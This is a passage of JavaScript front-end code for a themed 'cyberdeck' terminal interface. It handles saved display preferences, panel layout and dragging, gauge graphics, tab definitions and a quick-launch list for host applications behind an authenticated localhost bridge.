    fontSize: 12,
    fontFamily: 'jetbrains',
    fontColor: '#dcf6ff',
    accentColor: '#38ecff',
    opacity: 97,
    density: 'normal',
    cursorStyle: 'block',
    ecoMode: false,
    crtOverlay: false,
    sfx: true,
    autoScroll: true,
    showLeftRail: true,
    showBottomDock: true,
    kbdRgbMode: 'rainbow-wave',
    kbdRgbColor1: '#38ecff',
    kbdRgbColor2: '#2ef2a4',
    kbdRgbSpeed: 1.2,
    kbdRgbBrightness: 90,
    kbdRgbRipple: true,
    kbdRgbStyle: 'aura'
  });

  function loadDeckPrefs() {
    try {
      const raw = global.localStorage && global.localStorage.getItem(DECK_PREFS_KEY);
      if (!raw) return { ...DEFAULT_DECK_PREFS };
      const p = JSON.parse(raw);
      return {
        theme: DECK_THEMES[p.theme] ? p.theme : DEFAULT_DECK_PREFS.theme,
        fontSize: Math.max(10, Math.min(18, Number(p.fontSize) || 12)),
        fontFamily: DECK_FONTS[p.fontFamily] ? p.fontFamily : DEFAULT_DECK_PREFS.fontFamily,
        fontColor: /^#[0-9a-f]{6}$/i.test(p.fontColor || '') ? p.fontColor : DEFAULT_DECK_PREFS.fontColor,
        accentColor: /^#[0-9a-f]{6}$/i.test(p.accentColor || '') ? p.accentColor : DEFAULT_DECK_PREFS.accentColor,
        opacity: Math.max(78, Math.min(100, Number(p.opacity) || 97)),
        density: ['compact', 'normal', 'relaxed'].includes(p.density) ? p.density : 'normal',
        cursorStyle: ['block', 'underline', 'beam'].includes(p.cursorStyle) ? p.cursorStyle : 'block',
        ecoMode: Boolean(p.ecoMode),
        crtOverlay: Boolean(p.crtOverlay),
        sfx: p.sfx !== false,
        autoScroll: p.autoScroll !== false,
        showLeftRail: p.showLeftRail !== false,
        showBottomDock: p.showBottomDock !== false,
        kbdRgbMode: KBD_RGB_MODES[p.kbdRgbMode] ? p.kbdRgbMode : DEFAULT_DECK_PREFS.kbdRgbMode,
        kbdRgbColor1: /^#[0-9a-f]{6}$/i.test(p.kbdRgbColor1 || '') ? p.kbdRgbColor1 : DEFAULT_DECK_PREFS.kbdRgbColor1,
        kbdRgbColor2: /^#[0-9a-f]{6}$/i.test(p.kbdRgbColor2 || '') ? p.kbdRgbColor2 : DEFAULT_DECK_PREFS.kbdRgbColor2,
        kbdRgbSpeed: Math.max(0.4, Math.min(2.5, Number(p.kbdRgbSpeed) || 1.2)),
        kbdRgbBrightness: Math.max(30, Math.min(100, Number(p.kbdRgbBrightness) || 90)),
        kbdRgbRipple: p.kbdRgbRipple !== false,
        kbdRgbStyle: ['aura', 'full'].includes(p.kbdRgbStyle) ? p.kbdRgbStyle : 'aura'
      };
    } catch (_e) {
      return { ...DEFAULT_DECK_PREFS };
    }
  }

  function hexToRgbArray(hex) {
    const clean = String(hex || '#38ecff').replace('#', '');
    if (clean.length !== 6) return [56, 236, 255];
    const n = parseInt(clean, 16);
    if (!Number.isFinite(n)) return [56, 236, 255];
    return [(n >> 16) & 255, (n >> 8) & 255, n & 255];
  }

  function hslToRgbArray(hDeg, sPct, lPct) {
    const h = ((hDeg % 360) + 360) % 360 / 360;
    const s = sPct / 100;
    const l = lPct / 100;
    const q = l < 0.5 ? l * (1 + s) : l + s - l * s;
    const p = 2 * l - q;
    const hue2rgb = (t) => {
      let tt = t;
      if (tt < 0) tt += 1;
      if (tt > 1) tt -= 1;
      if (tt < 1 / 6) return p + (q - p) * 6 * tt;
      if (tt < 1 / 2) return q;
      if (tt < 2 / 3) return p + (q - p) * (2 / 3 - tt) * 6;
      return p;
    };
    return [Math.round(hue2rgb(h + 1 / 3) * 255), Math.round(hue2rgb(h) * 255), Math.round(hue2rgb(h - 1 / 3) * 255)];
  }

  function hexToRgbTriplet(hex) {
    const clean = String(hex || '#38ecff').replace('#', '');
    if (clean.length !== 6) return '56, 236, 255';
    const n = parseInt(clean, 16);
    if (!Number.isFinite(n)) return '56, 236, 255';
    return `${(n >> 16) & 255}, ${(n >> 8) & 255}, ${n & 255}`;
  }

  function buildGaugeRingSvg(isRam) {
    const ns = 'http://www.w3.org/2000/svg';
    const svg = document.createElementNS(ns, 'svg');
    svg.setAttribute('viewBox', '0 0 80 80');
    svg.setAttribute('class', 'cmd-gauge-ring');
    svg.setAttribute('aria-hidden', 'true');
    const bg = document.createElementNS(ns, 'circle');
    bg.setAttribute('cx', '40');
    bg.setAttribute('cy', '40');
    bg.setAttribute('r', '32');
    bg.setAttribute('class', 'cmd-gauge-ring__bg');
    const fg = document.createElementNS(ns, 'circle');
    fg.setAttribute('cx', '40');
    fg.setAttribute('cy', '40');
    fg.setAttribute('r', '32');
    fg.setAttribute('stroke-dasharray', '201.06');
    fg.setAttribute('stroke-dashoffset', '165');
    fg.setAttribute('class', `cmd-gauge-ring__val${isRam ? ' cmd-gauge-ring__val--ram' : ''}`);
    svg.appendChild(bg);
    svg.appendChild(fg);
    return { svg, fg };
  }

  function buildCommandDeck() {
    let overlay = document.getElementById('hud-command-modal');
    if (overlay) return overlay;

    let terminalUnlocked = isTerminalAuthorized();
    let bootPlayed = false;
    let introPlayedThisPage = false;
    let activeShellMode = 'fs-os'; // 'fs-os' | 'powershell' | 'cmd'
    let activeDeckTab = 'sysmon';  // 'sysmon' | 'shell' | 'files' | 'programs' | 'network' | 'satellites' | 'threats' | 'scan' | 'settings'
    let companionVisible = false;
    let deckPrefs = loadDeckPrefs();

    const DECK_LAYOUT_KEY = 'fs_cyberdeck_layout_v10';
    const DEFAULT_DECK_LAYOUT = Object.freeze({
      colOrder: ['rail', 'center', 'main'],
      undocked: { rail: false, center: false, main: false, bottom: false },
      kbdDocked: false,
      kbdDockPos: 'bottom',
      bottomDockPos: 'bottom',
      pos: {}
    });
    function loadDeckLayout() {
      try {
        const raw = global.localStorage && global.localStorage.getItem(DECK_LAYOUT_KEY);
        if (!raw) return { colOrder: [...DEFAULT_DECK_LAYOUT.colOrder], undocked: { ...DEFAULT_DECK_LAYOUT.undocked }, kbdDocked: false, kbdDockPos: 'bottom', bottomDockPos: 'bottom', pos: {} };
        const p = JSON.parse(raw);
        const validCols = ['rail', 'center', 'main'];
        const colOrder = Array.isArray(p.colOrder) && validCols.every((c) => p.colOrder.includes(c)) && p.colOrder.length === 3
          ? p.colOrder.slice()
          : [...DEFAULT_DECK_LAYOUT.colOrder];
        const u = p.undocked && typeof p.undocked === 'object' ? p.undocked : {};
        return {
          colOrder,
          undocked: {
            rail: Boolean(u.rail),
            center: Boolean(u.center),
            main: Boolean(u.main),
            bottom: Boolean(u.bottom)
          },
          kbdDocked: Boolean(p.kbdDocked),
          kbdDockPos: 'bottom',
          bottomDockPos: p.bottomDockPos === 'top' ? 'top' : 'bottom',
          pos: p.pos && typeof p.pos === 'object' ? { ...p.pos } : {}
        };
      } catch (_e) {
        return { colOrder: [...DEFAULT_DECK_LAYOUT.colOrder], undocked: { ...DEFAULT_DECK_LAYOUT.undocked }, kbdDocked: false, kbdDockPos: 'bottom', bottomDockPos: 'bottom', pos: {} };
      }
    }
    let deckLayout = loadDeckLayout();
    let floatingPanelZ = 9420;
    function saveDeckLayout() {
      try {
        if (global.localStorage) global.localStorage.setItem(DECK_LAYOUT_KEY, JSON.stringify(deckLayout));
      } catch (_e) { /* storage disabled */ }
    }
    function bringPanelToFront(el) {
      if (!el) return;
      floatingPanelZ += 1;
      el.style.zIndex = String(floatingPanelZ);
    }

    let hostAuthState = {
      checked: false,
      authenticated: false,
      totpEnabled: false,
      csrfToken: null,
      sysinfo: null,
      fsData: null,
      pwshState: null,
      programsData: null,
      cwd: '',
      showAuthBox: false
    };
    let deckManifest = { version: '12.0.0', kernel: 'TERMINAL DECK // FS-OS // CYBERDECK v12.0.0', syncedAt: '', latestRelease: '' };
    let progCategoryFilter = 'ALL';
    let progSearchQuery = '';
    let satSearchQuery = '';
    let threatSearchQuery = '';
    let consoleSubMode = 'powershell'; // 'powershell' | 'cmd' inside the ⚡ POWERSHELL console tab
    const shellExecLog = [];
    const cpuHistory = new Array(48).fill(18);
    const ramHistory = new Array(48).fill(36);
    let cachedSatFeed = null;
    let cachedThreatFeed = null;
    let lastScanResult = null;
    let deckAnimId = 0;
    let lastAnimDrawTs = 0;
    let sysPollTimer = null;
    const cmdHistory = [];
    let historyIdx = -1;

    function playDeckSfx(kind) {
      if (deckPrefs.sfx) playHudSfx(kind);
    }

    function saveDeckPrefs() {
      try {
        if (global.localStorage) global.localStorage.setItem(DECK_PREFS_KEY, JSON.stringify(deckPrefs));
      } catch (_e) { /* storage disabled */ }
    }

    // --- RIGHT PANE: Main Interactive Terminal Elements ---
    const outputEl = SEC.el('div', {
      id: 'hud-cmd-output',
      className: 'cmd-output cmd-output--linux',
      role: 'log',
      'aria-live': 'polite'
    });

    const promptPrefixEl = SEC.el('span', {
      id: 'hud-cmd-prompt',
      className: 'cmd-prompt-prefix',
      text: 'fs-os@tty0:~$'
    });

    const authBadgeEl = SEC.el('span', {
      id: 'hud-cmd-auth-badge',
      className: 'cmd-auth-badge cmd-auth-badge--locked',
      text: 'TTY0 // LOCKED'
    });

    const diodeEl = SEC.el('span', {
      id: 'hud-cmd-diode',
      className: 'hud-diode hud-diode--amber'
    });

    const inputEl = SEC.el('input', {
      id: 'hud-cmd-input',
      type: 'text',
      className: 'hud-input cmd-linux-input',
      placeholder: 'Enter command...',
      autocomplete: 'off',
      spellcheck: 'false',
      'aria-label': 'FS-OS Agentic Cyberdeck Terminal Input'
    });

    const shellModeBar = SEC.el('div', { id: 'hud-cmd-shell-modes', className: 'cmd-shell-modes', hidden: true });
    const chipsWrap = SEC.el('div', { id: 'hud-cmd-chips', className: 'cmd-chips cmd-chips--minimal' });

    // --- TOP DEDICATED UPPERMOST NAVIGATION CONTAINER (NEVER OVERLAPPED!) ---
    const deckHostBadge = SEC.el('span', { id: 'cmd-deck-host-badge', className: 'cmd-auth-badge cmd-auth-badge--locked', text: 'HOST BRIDGE // VAULT AUTH REQ' });
    const deckClockEl = SEC.el('span', { id: 'cmd-deck-clock', className: 'cmd-deck-clock', text: 'SYNCING UTC...' });
    const deckTabsBar = SEC.el('div', { id: 'cmd-deck-tabs', className: 'cmd-topbar__nav', role: 'tablist', 'aria-label': 'Cyberdeck Navigation Modules' });

    const topUpdateBtn = SEC.el('button', {
      type: 'button',
      id: 'cmd-top-update-btn',
      className: 'cmd-mini-btn cmd-mini-btn--ok',
      text: '↻ UPDATE',
      title: 'Sync latest Cyberdeck manifest, live feeds & host bridge telemetry',
      onClick: () => runDeckUpdate(false)
    });
    const topKbdBtn = SEC.el('button', {
      type: 'button',
      id: 'cmd-top-kbd-btn',
      className: 'cmd-mini-btn',
      text: '⌨ KEYBOARD',
      title: 'Toggle Customized Floating Touch-Screen Keyboard',
      onClick: () => toggleFloatingKeyboard()
    });
    const topAuthBtn = SEC.el('button', {
      type: 'button',
      id: 'cmd-deck-auth-btn',
      className: 'cmd-mini-btn cmd-mini-btn--amber',
      text: 'AUTH HOST',
      title: 'Authenticate Admin Vault to unlock real localhost PowerShell, CMD, Directory & Programs',
      onClick: () => {
        hostAuthState.showAuthBox = !hostAuthState.showAuthBox;
        renderCompanionBody();
      }
    });
    const topRailBtn = SEC.el('button', {
      type: 'button',
      className: 'cmd-mini-btn',
      text: '◀ RAIL',
      title: 'Show / Hide Left Hardware & Launcher Rail',
      onClick: () => {
        deckPrefs.showLeftRail = !deckPrefs.showLeftRail;
        saveDeckPrefs();
        applyDeckPrefsToDom();
      }
    });
    const topDockBtn = SEC.el('button', {
      type: 'button',
      className: 'cmd-mini-btn',
      text: '▼ DOCK',
      title: 'Show / Hide Bottom Live Telemetry Strip',
      onClick: () => {
        deckPrefs.showBottomDock = !deckPrefs.showBottomDock;
        saveDeckPrefs();
        applyDeckPrefsToDom();
      }
    });
    const topResetLayoutBtn = SEC.el('button', {
      type: 'button',
      id: 'cmd-top-reset-layout-btn',
      className: 'cmd-mini-btn',
      text: '⊞ RESET',
      title: 'Reset & Re-Dock All Arrangeable HUD Panels and Keyboard',
      onClick: () => resetDeckLayout()
    });
    const topIntroBtn = SEC.el('button', {
      type: 'button',
      id: 'cmd-top-intro-btn',
      className: 'cmd-mini-btn',
      text: '▶ INTRO',
      title: 'Replay Futuristic Softwares Cinematic Matrix & 3D Earth Splash',
      onClick: () => playCyberdeckIntro(null, true)
    });
    const topVDisplayBtn = SEC.el('button', {
      type: 'button',
      id: 'cmd-top-vdisplay-btn',
      className: 'cmd-mini-btn',
      text: '📺 V-DISPLAY',
      title: 'Toggle Optional Virtual Screen Display Desktop (Supports Full Mode & Hide)',
      onClick: () => toggleVirtualDisplay()
    });

    const topBarEl = SEC.el('header', {
      id: 'hud-cmd-topbar',
      className: 'cmd-topbar is-hidden',
      'aria-label': 'Cyberdeck Uppermost Navigation & Control Container'
    }, [
      SEC.el('div', { className: 'cmd-topbar__row' }, [
        SEC.el('div', { className: 'hud-window__titlegroup' }, [
          SEC.el('span', { className: 'hud-diode hud-diode--cyan' }),
          SEC.el('span', { id: 'cmd-top-kernel', text: `TERMINAL DECK // FS-OS // CYBERDECK v${deckManifest.version}` }),
          deckHostBadge
        ]),
        SEC.el('div', { className: 'cmd-companion-head-right' }, [
          deckClockEl,
          topUpdateBtn,
          topVDisplayBtn,
          topKbdBtn,
          topResetLayoutBtn,
          topIntroBtn,
          topAuthBtn,
          topRailBtn,
          topDockBtn,
          SEC.el('button', {
            type: 'button',
            className: 'cmd-mini-btn',
            text: '🌍 WORLD',
            title: 'Open God\'s Eye Real 3D Earth & Cyber OSINT',
            onClick: () => {
              closeOverlay(overlay);
              if (global.FS_WORLD) global.FS_WORLD.open();
            }
          }),
          SEC.el('button', {
            type: 'button',
            className: 'hud-window__close',
            text: 'ESC',
            onClick: () => closeOverlay(overlay)
          })
        ])
      ]),
      deckTabsBar
    ]);

    const panelUndockBtns = {};
    function buildPanelArrangeControls(panelKey, allowSwap) {
      const undockBtn = SEC.el('button', {
        type: 'button',
        id: `cmd-undock-${panelKey}-btn`,
        className: 'cmd-panel-ctrl-btn cmd-panel-ctrl-btn--amber',
        text: '⬈',
        title: 'Undock / Dock Panel (Drag anywhere when undocked)',
        onClick: (e) => {
          e.stopPropagation();
          togglePanelUndock(panelKey);
        }
      });
      panelUndockBtns[panelKey] = undockBtn;
      const kids = [];
      if (allowSwap) {
        kids.push(
          SEC.el('button', {
            type: 'button',
            className: 'cmd-panel-ctrl-btn',
            text: '◀',
            title: 'Move Panel Left in Cyberdeck Layout',
            onClick: (e) => { e.stopPropagation(); swapDockedColumn(panelKey, -1); }
          }),
          SEC.el('button', {
            type: 'button',
            className: 'cmd-panel-ctrl-btn',
            text: '▶',
            title: 'Move Panel Right in Cyberdeck Layout',
            onClick: (e) => { e.stopPropagation(); swapDockedColumn(panelKey, 1); }
          })
        );
      }
      kids.push(undockBtn);
      return SEC.el('div', { className: 'cmd-panel-ctrl-group' }, kids);
    }

    // --- LEFT HARDWARE GAUGES, PER-CORE CPU EQUALIZER, OSCILLOSCOPE & QUICK PC PROGRAM LAUNCHER RAIL ---
    const cpuRing = buildGaugeRingSvg(false);
    const ramRing = buildGaugeRingSvg(true);
    const railCpuVal = SEC.el('span', { className: 'cmd-gauge-num', text: '18%' });
    const railRamVal = SEC.el('span', { className: 'cmd-gauge-num', text: '36%' });
    const railCoreBarsEl = SEC.el('div', { id: 'cmd-rail-core-bars', className: 'cmd-core-bars', title: 'Live Per-Core CPU Utilization Equalizer' });
    const railOscCanvas = SEC.el('canvas', { id: 'cmd-rail-osc-canvas', className: 'cmd-rail-osc', 'aria-hidden': 'true' });
    const railSatsVal = SEC.el('span', { className: 'cmd-rail-stat__v', text: '322 LIVE' });
    const railThreatsVal = SEC.el('span', { className: 'cmd-rail-stat__v', text: '109+ IOCs' });
    const railWorldVal = SEC.el('span', { className: 'cmd-rail-stat__v', text: 'UNLOCKED' });
    const railBuildVal = SEC.el('span', { className: 'cmd-rail-stat__v', text: 'v10.0.0' });

    const QUICK_RAIL_APPS = [
      ['chrome', '🌐 CHROME'],
      ['powershell', '⚡ PWSH 7'],
      ['cmd', '▣ CMD'],
      ['explorer', '📂 EXPLORER'],
      ['code', '💻 VS CODE'],
      ['notepad', '📝 NOTEPAD'],
      ['calc', '🧮 CALC'],
      ['taskmgr', '📊 TASKMGR'],
      ['settings', '⚙ WIN SET'],
      ['control', '🎛 CONTROL'],
      ['paint', '🎨 PAINT'],
      ['snip', '✂ SNIP']
    ];

    const railHeadEl = SEC.el('div', { className: 'cmd-rail__head cmd-panel-drag-handle' }, [
      SEC.el('span', { text: '◈ HARDWARE & LAUNCHER' }),
      SEC.el('div', { className: 'cmd-panel-ctrl-group' }, [
        SEC.el('span', { id: 'cmd-rail-fps', text: '60 FPS' }),
        buildPanelArrangeControls('rail', true)
      ])
    ]);

    const leftRailEl = SEC.el('aside', {
      id: 'hud-cmd-left-rail',
      className: 'cmd-left-rail is-hidden',
      'aria-label': 'Hardware Telemetry Gauges & Host Program Launcher'
    }, [
      railHeadEl,
      SEC.el('div', { className: 'cmd-rail__body' }, [
        SEC.el('div', { className: 'cmd-gauges-row' }, [
          SEC.el('div', { className: 'cmd-gauge-card' }, [cpuRing.svg, railCpuVal, SEC.el('span', { className: 'cmd-gauge-lbl', text: 'CPU LOAD' })]),
          SEC.el('div', { className: 'cmd-gauge-card' }, [ramRing.svg, railRamVal, SEC.el('span', { className: 'cmd-gauge-lbl', text: 'RAM USAGE' })])
        ]),
        railCoreBarsEl,
        railOscCanvas,
        SEC.el('div', { className: 'cmd-rail-stats' }, [
          SEC.el('div', { className: 'cmd-rail-stat' }, [SEC.el('span', { className: 'cmd-rail-stat__k', text: '3D ORBITAL' }), railSatsVal]),
          SEC.el('div', { className: 'cmd-rail-stat' }, [SEC.el('span', { className: 'cmd-rail-stat__k', text: 'CYBER IOCs' }), railThreatsVal]),
          SEC.el('div', { className: 'cmd-rail-stat' }, [SEC.el('span', { className: 'cmd-rail-stat__k', text: 'WORLD GATE' }), railWorldVal]),
          SEC.el('div', { className: 'cmd-rail-stat' }, [SEC.el('span', { className: 'cmd-rail-stat__k', text: 'DECK BUILD' }), railBuildVal])
        ]),
        SEC.el('div', { className: 'cmd-deck-sec-lbl', text: 'HOST PC QUICK LAUNCH' }),
        SEC.el('div', { className: 'cmd-rail-apps' }, QUICK_RAIL_APPS.map(([appKey, lbl]) =>
          SEC.el('button', {
            type: 'button',
            className: 'cmd-app-tile',
            text: lbl,
            title: `Launch ${lbl} on Host PC`,
            onClick: () => {
              if (appKey === 'powershell') {
                enterPowerShellConsole('');
              } else if (appKey === 'cmd') {
                enterCmdConsole('');
              } else {
                launchHostApp(appKey);
              }
            }
          })
        )),
        SEC.el('button', {
          type: 'button',
          className: 'cmd-mini-btn',
          text: '🚀 BROWSE ALL PC PROGRAMS',
          onClick: () => {
            setCompanionOpen(true, 'programs');
            if (hostAuthState.authenticated && !hostAuthState.programsData) fetchHostPrograms();
          }
        })
      ])
    ]);

    // --- CENTER STAGE WORKSPACE ---
    const bgCanvas = SEC.el('canvas', { id: 'cmd-deck-bg-canvas', className: 'cmd-deck-bg-canvas', 'aria-hidden': 'true' });
    const deckCpuText = SEC.el('span', { id: 'cmd-deck-cpu-val', text: 'CPU --%' });
    const deckCpuFill = SEC.el('div', { id: 'cmd-deck-cpu-fill', className: 'cmd-meter__fill' });
    const deckRamText = SEC.el('span', { id: 'cmd-deck-ram-val', text: 'RAM --%' });
    const deckRamFill = SEC.el('div', { id: 'cmd-deck-ram-fill', className: 'cmd-meter__fill cmd-meter__fill--emerald' });
    const deckCwdEl = SEC.el('span', { id: 'cmd-deck-cwd', className: 'cmd-deck-cwd', text: 'CWD // BROWSER SANDBOX' });
    const deckBodyEl = SEC.el('div', { id: 'cmd-deck-body', className: 'cmd-deck-body' });

    const deckToggleBtn = SEC.el('button', {
      type: 'button',
      id: 'hud-cmd-toggle-deck',
      className: 'cmd-mini-btn',
      text: 'FULL OS',
      hidden: true,
      title: 'Toggle Full-Screen Multi-Panel Cyberdeck OS',
      onClick: () => setCompanionOpen(!companionVisible)
    });

    const companionDragBar = SEC.el('div', { className: 'cmd-companion-telemetry-bar cmd-panel-drag-handle' }, [
      SEC.el('div', { className: 'cmd-meter' }, [
        deckCpuText,
        SEC.el('div', { className: 'cmd-meter__track' }, [deckCpuFill])
      ]),
      SEC.el('div', { className: 'cmd-meter' }, [
        deckRamText,
        SEC.el('div', { className: 'cmd-meter__track' }, [deckRamFill])
      ]),
      deckCwdEl,
      buildPanelArrangeControls('center', true)
    ]);

    const companionWin = SEC.el('section', {
      id: 'hud-cmd-companion',
      className: 'cmd-companion-win is-hidden',
      'aria-label': 'FS-OS Cyberdeck Primary Workspace Stage'
    }, [
      bgCanvas,
      SEC.el('div', { className: 'cmd-companion-inner' }, [
        companionDragBar,
        deckBodyEl
      ])
    ]);

    // --- BOTTOM MULTI-STREAM TELEMETRY HUD DOCK (Drag / Resize / Snap Top, Bottom, Left, Right or Float + Pop-Out Cards!) ---
    const bottomThreatsBody = SEC.el('div', { className: 'cmd-bottom-card__body' });
    const bottomExecBody = SEC.el('div', { className: 'cmd-bottom-card__body' });
    const bottomKernelBody = SEC.el('div', { className: 'cmd-bottom-card__body' });
    const bottomDockGrid = SEC.el('div', { className: 'cmd-bottom-dock__grid' });
    const DOCK_POS_CYCLE = ['bottom', 'top', 'left', 'right'];
    const bottomDockBar = SEC.el('div', { className: 'cmd-bottom-dock__bar cmd-panel-drag-handle' }, [
      SEC.el('span', { text: '◈ LIVE TELEMETRY & EXECUTION DOCK (DRAG / RESIZE / SNAP TOP-BTM-L-R)' }),
      SEC.el('div', { className: 'cmd-panel-ctrl-group' }, [
        SEC.el('button', {
          type: 'button',
          className: 'cmd-panel-ctrl-btn',
          text: '⇅ SNAP POS',
          title: 'Cycle Telemetry Dock position: Bottom → Top → Left Column → Right Column',
          onClick: (e) => {
            e.stopPropagation();
            const cur = DOCK_POS_CYCLE.indexOf(deckLayout.bottomDockPos || 'bottom');
            deckLayout.bottomDockPos = DOCK_POS_CYCLE[(cur + 1) % DOCK_POS_CYCLE.length];
            deckLayout.undocked.bottom = false;
            // Re-dock any popped telemetry cards cleanly when cycling dock position so none ever sit offscreen
            bottomDockGrid.querySelectorAll('.cmd-bottom-card.is-popped-card').forEach((c) => {
              c.classList.remove('is-popped-card');
              c.style.left = '';
              c.style.top = '';
              c.style.width = '';
              c.style.height = '';
              c.style.zIndex = '';
              const pb = c.querySelector('.cmd-bottom-card__head .cmd-panel-ctrl-group .cmd-mini-btn:last-child');
              if (pb) pb.textContent = '⬈';
            });
            saveDeckLayout();
            applyDeckLayoutToDom();
            playDeckSfx('tty-key');
          }
        }),
        buildPanelArrangeControls('bottom', false)
      ])
    ]);

    function makeDockTelemetryCard(cardId, titleTxt, actionBtn, bodyEl) {
      let popDrag = null;
      const popBtn = SEC.el('button', {
        type: 'button',
        className: 'cmd-mini-btn',
        text: '⬈',
        title: 'Pop out card to freely drag, resize & magnetically snap anywhere (click again to re-dock)',
        onClick: (e) => {
          e.stopPropagation();
          const isPop = cardEl.classList.toggle('is-popped-card');
          popBtn.textContent = isPop ? '⬋' : '⬈';
          if (isPop) {
            const r = cardEl.getBoundingClientRect();
            cardEl.style.left = `${Math.max(12, Math.min(global.innerWidth - 360, Math.round(r.left)))}px`;
            cardEl.style.top = `${Math.max(58, Math.min(global.innerHeight - 220, Math.round(r.top - 40)))}px`;
            cardEl.style.width = `${Math.max(310, Math.min(520, Math.round(r.width)))}px`;
            cardEl.style.height = '190px';
            cardEl.style.zIndex = String(++floatingPanelZ);
          } else {
            cardEl.style.left = '';
            cardEl.style.top = '';
            cardEl.style.width = '';
            cardEl.style.height = '';
            cardEl.style.zIndex = '';
          }
          playDeckSfx('tty-key');
        }
      });
      const headEl = SEC.el('div', { className: 'cmd-bottom-card__head cmd-panel-drag-handle' }, [
        SEC.el('span', { text: titleTxt }),
        SEC.el('div', { className: 'cmd-panel-ctrl-group' }, [actionBtn, popBtn])
      ]);
      const cardEl = SEC.el('div', { className: 'cmd-bottom-card', 'data-dock-card': cardId }, [headEl, bodyEl]);

      headEl.addEventListener('pointerdown', (e) => {
        if (e.target.closest('button, input, select, a')) return;
        const r = cardEl.getBoundingClientRect();
        popDrag = { sx: e.clientX, sy: e.clientY, dx: e.clientX - r.left, dy: e.clientY - r.top, moved: false };
        if (cardEl.classList.contains('is-popped-card')) cardEl.style.zIndex = String(++floatingPanelZ);
        try { headEl.setPointerCapture(e.pointerId); } catch (_e) { /* ignore */ }
      });
      headEl.addEventListener('pointermove', (e) => {
        if (!popDrag) return;
        if (!popDrag.moved && Math.hypot(e.clientX - popDrag.sx, e.clientY - popDrag.sy) < 10) return;
        if (!popDrag.moved) {
          popDrag.moved = true;
          if (!cardEl.classList.contains('is-popped-card')) {
            const r = cardEl.getBoundingClientRect();
            cardEl.classList.add('is-popped-card');
            popBtn.textContent = '⬋';
            cardEl.style.width = `${Math.max(300, Math.min(480, Math.round(r.width)))}px`;
            cardEl.style.height = '185px';
            cardEl.style.zIndex = String(++floatingPanelZ);
          }
        }
        const snapped = computeMagneticSnap(`card-${cardId}`, e.clientX - popDrag.dx, e.clientY - popDrag.dy, cardEl.offsetWidth || 340, cardEl.offsetHeight || 185);
        cardEl.style.left = `${Math.round(snapped.x)}px`;
        cardEl.style.top = `${Math.round(snapped.y)}px`;
      });
      const endCardDrag = (e) => {
        if (!popDrag) return;
        const moved = popDrag.moved;
        popDrag = null;
        if (!moved) return;
        // Drop back into bottomDockGrid if released over the dock bar/grid!
        const dr = bottomDockEl.getBoundingClientRect();
        if (e && e.clientX >= dr.left && e.clientX <= dr.right && e.clientY >= dr.top && e.clientY <= dr.bottom) {
          cardEl.classList.remove('is-popped-card');
          popBtn.textContent = '⬈';
          cardEl.style.left = '';
          cardEl.style.top = '';
          cardEl.style.width = '';
          cardEl.style.height = '';
          cardEl.style.zIndex = '';
          playDeckSfx('tty-auth-ok');
        }
      };
      headEl.addEventListener('pointerup', endCardDrag);
      headEl.addEventListener('pointercancel', endCardDrag);
      return cardEl;
    }

    bottomDockGrid.appendChild(makeDockTelemetryCard(
      'threats',
      '⚔ LIVE GLOBAL CYBER ATTACK STREAM',
      SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: 'OPEN', onClick: () => setCompanionOpen(true, 'threats') }),
      bottomThreatsBody
    ));
    bottomDockGrid.appendChild(makeDockTelemetryCard(
      'exec',
      '⚡ HOST POWERSHELL / CMD / LAUNCH LOG',
      SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: 'PWSH', onClick: () => enterPowerShellConsole('') }),
      bottomExecBody
    ));
    bottomDockGrid.appendChild(makeDockTelemetryCard(
      'kernel',
      '◈ FS-OS KERNEL & UPDATE TELEMETRY',
      SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '⚙', title: 'Open Cyberdeck Settings', onClick: () => setCompanionOpen(true, 'settings') }),
      bottomKernelBody
    ));

    const bottomDockEl = SEC.el('section', {
      id: 'hud-cmd-bottom-dock',
      className: 'cmd-bottom-dock is-hidden',
      'aria-label': 'Live Cyber Threat, Host Activity & Kernel Telemetry Strip'
    }, [
      bottomDockBar,
      bottomDockGrid
    ]);

    const LOCKED_QUICK_CMDS = ['quests', 'hop next', 'ls', 'tools', 'tracks', 'rank', 'ctf-hud', 'help'];
    const UNLOCKED_QUICK_CMDS = ['help', 'vdisplay', 'update', 'powershell', 'cmd', 'programs', 'files', 'ip', 'satellites', 'threats', 'settings', 'world', 'clear', 'logout'];

    const UNLOCKED_AUTOCOMPLETE = [
      'help', 'vdisplay', 'vscreen', 'desktop', 'reset-layout', 'dock-kbd', 'keyboard', 'kbd', 'intro',
      'update', 'fs-update', 'upgrade', 'settings', 'config', 'theme', 'fontsize', 'programs', 'apps',
      'python', 'python3', 'py', 'pip', 'pip3', 'node', 'npm', 'npx', 'git', 'gh', 'winget',
      'agent', 'auth', 'neofetch', 'sysmon', 'status', 'audit', 'scan', 'uname', 'whoami', 'id',
      'pwd', 'ls', 'dir', 'files', 'cd', 'cat', 'ps', 'top', 'dmesg', 'ifconfig', 'ip', 'netstat', 'ping',
      'powershell', 'pwsh', 'cmd', 'run', 'open', 'launch', 'start', 'date', 'uptime', 'free', 'df', 'env',
      'history', 'echo', 'sha256', 'base64', 'satellites', 'threats', 'world', 'incidents', 'archive', 'stats',
      'defense', 'projects', 'templates', 'graphics', 'mobile', 'softwares', 'store', 'biodata', 'device',
      'goto', 'deck', 'clear', 'logout', 'exit'
    ];

    const DECK_TAB_DEFS = [
      ['sysmon', '◈ SYSMON'],
      ['shell', '⚡ POWERSHELL'],
      ['vdisplay', '📺 V-DISPLAY'],
      ['files', '📁 DIRECTORY'],
      ['programs', '🚀 PROGRAMS'],
      ['network', '🌐 NET / IP'],
      ['satellites', '🛰 SATELLITES'],
      ['threats', '⚔ THREATS'],
      ['scan', '🔍 SCAN / AUDIT'],
      ['settings', '⚙ SETTINGS']
    ];

    function applyDeckPrefsToDom() {
      if (!overlay) return;
      const t = DECK_THEMES[deckPrefs.theme] || DECK_THEMES['cyber-cyan'];
      const fontObj = DECK_FONTS[deckPrefs.fontFamily] || DECK_FONTS.jetbrains;
      const accentHex = deckPrefs.accentColor || t.accent;
      const fgHex = deckPrefs.fontColor || t.fg;
      const lineH = deckPrefs.density === 'compact' ? '1.34' : deckPrefs.density === 'relaxed' ? '1.72' : '1.5';

      overlay.style.setProperty('--deck-accent', accentHex);
      overlay.style.setProperty('--deck-accent-rgb', hexToRgbTriplet(accentHex));
      overlay.style.setProperty('--deck-fg', fgHex);
      overlay.style.setProperty('--deck-fg-dim', t.dim);
      overlay.style.setProperty('--deck-bg', t.bg);
